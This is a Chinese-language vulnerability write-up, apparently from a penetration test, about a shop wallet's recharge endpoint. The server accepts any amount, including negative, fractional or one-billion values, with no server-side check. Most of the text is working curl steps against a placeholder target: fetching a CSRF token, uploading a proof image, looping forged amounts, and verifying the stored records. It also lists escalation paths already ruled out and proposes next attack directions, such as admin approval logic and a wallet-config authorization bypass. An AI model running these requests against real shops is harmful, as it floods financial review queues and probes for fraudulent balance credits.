# 站内钱包充值申请：金额正负/上限/精度/充值方式配置全不校验，可凭空生成待审核充值单

## 结论边界
- 已成立：普通账号可提交 amount = -1 / 0.01 / 1000000000 等任意值，服务端一律 code:0「申请成功」并落库为 status=1（待审核）的 customer_recharge 记录；提交时附带任意上传凭证图即可。
- 未成立：余额未自增（before_balance / after_balance 均为 null，order 为 null）；不存在可用于推进审核态的客户端参数；该模块无 charge_cash_confirm/approve/notify/callback/review 路由。故这是「财务金额服务端零校验 + 可无成本批量造待审单」，不是「已充值/已提现」。

## 站点性质
- Laravel 系商城（BeikeShop 分支），会话 Cookie：hc_topup_session / XSRF-TOKEN，写操作需 X-CSRF-TOKEN
- 前端为内联 Vue：`el-input-number :min="1" :precision="0"`，提交 `$http.post("/x_wallet_pay/charge_cash_apply", this.chargeCashApply)`
- 关键点：**下限 1、整数精度只在客户端**；服务端不复核，也不校验是否已配置充值方式

## 前置（全部自助可得）
1. 任一已登录普通客户账号（自助注册：POST /login/code 空 turnstile_token 发码 → 邮箱码登录）
2. 从任一页面 `<meta name="csrf-token">` 取 token；Cookie 用 hc_topup_session / XSRF-TOKEN
3. 一张无害图片作凭证（先 POST /x_wallet_pay/qr_code_upload 取回 path）

## Step 0 取 CSRF 与上传凭证
```bash
curl -sk -b cj.txt -c cj.txt "https://<TARGET>/x_wallet_pay/balance_logs" \
  | grep -o 'name="csrf-token" content="[^"]*"'
# → <csrf>

curl -sk -b cj.txt -X POST "https://<TARGET>/x_wallet_pay/qr_code_upload" \
  -H "X-CSRF-TOKEN: <csrf>" \
  -F 'file=@probe.png;type=image/png' -F 'type=x_wallet_pay'
# 200 {"url":"https://<TARGET>/uploads/<md5>.png","path":"/uploads/<md5>.png"}
```

## Step 1 提交任意金额（核心请求）
```bash
for A in 1 0.01 -1 1000000000; do
  curl -sk -b cj.txt -X POST "https://<TARGET>/x_wallet_pay/charge_cash_apply" \
    -H 'Content-Type: application/json' -H "X-CSRF-TOKEN: <csrf>" \
    --data "{\"amount\":\"$A\",\"img\":\"/uploads/<md5>.png\",\"wallet_config_id\":0}"
  echo
done
# 期望全部 200 {"code":0,"msg":"申请成功"}
```

## Step 2 落库核对（真值，不看前端）
```bash
curl -sk -b cj.txt "https://<TARGET>/x_wallet_pay/balance_logs_data?page=1&pageSize=20" \
  -H 'Accept: application/json'
# logs.total 递增；新增记录 action=customer_recharge、status=1（前端映射 Recharging 待审核）、
# before_balance=null、after_balance=null、order=null
# format_amount 分别显示 $1.00 / $0.01 / -$1.00 / $1,000,000,000.00
```

## 判据
- 成立：非法金额（<=0 / 超上限 / 小数）仍返回 code:0，且 balance_logs_data 出现对应 amount、status=1、before/after_balance=null 的记录
- 证伪：amount<1 或超上限返回非 0 code；落库时被归一化/置 0；或日志中查不到这些记录
- 基线对照（很重要）：前端 `:min="1" :precision="0"`，且 Recharge 按钮 `v-if="userWalletConfig != null"` —— 无充值方式时按钮根本不显示，后端却照收，证明是服务端缺失校验而非前端放宽

## 阴性边界（实测已排除的升级路径）
- 客户端传 status/state（`status:2` / `"approved"` / `state:"approved"` / `status:3`）一律被忽略，读回仍是 status=1
- 该模块无 charge_cash_confirm / approve / notify / callback / review 路由（GET=404 / POST=405，需用已知路由 419、随机路由 405 校准 oracle）
- 支付页 /orders/<number>/pay 全文不含 x_wallet_pay，站内钱包扣款端点未找到 → 「伪造充值 → 自增余额 → paid 发卡」未打通
- 余额未自增：before/after_balance 均 null

## 影响与后续可打方向
- 可零成本生成任意金额（含负数与 10 亿）的待审核充值单，污染财务审核队列；若后台审核逻辑对负数/异常值无二次校验，存在入账或冲正风险
- 下一步：找后台审核侧（管理端 confirm/approve）是否按提交值直接入账，以及 wallet_config_id 越权（本次传 1 也 code:0）